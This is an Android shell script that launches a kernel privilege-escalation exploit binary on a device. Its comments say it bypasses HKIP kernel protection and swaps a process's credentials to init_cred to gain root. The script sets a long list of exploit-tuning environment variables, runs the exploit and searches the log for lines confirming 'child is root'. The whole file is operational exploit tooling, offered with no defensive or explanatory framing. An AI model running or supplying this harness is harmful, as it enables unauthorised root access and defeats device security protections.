#!/system/bin/sh
# L5 with the HKIP bitmap allowlist: set the victim's uid/gid baseline bits,
# then swap its cred to init_cred.  If HKIP's bits are honouring EL1 writes,
# the victim reports uid 0 and stays alive.
#   $1 = tag  $2 = extra env
cd /data/local/tmp || exit 1
TAG=${1:-h1}
EXTRA=$2
LOG=/data/local/tmp/hk_$TAG.log
echo "tag=$TAG boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_HKIP_ALLOW=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 $EXTRA \
    timeout 500 ./glkKJ --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
rc=$?
echo "rc=$rc"
grep -E 'child_pid|HKIP allowlist|L5:|child uid|child is root|did not report|handoff' "$LOG" | tail -16
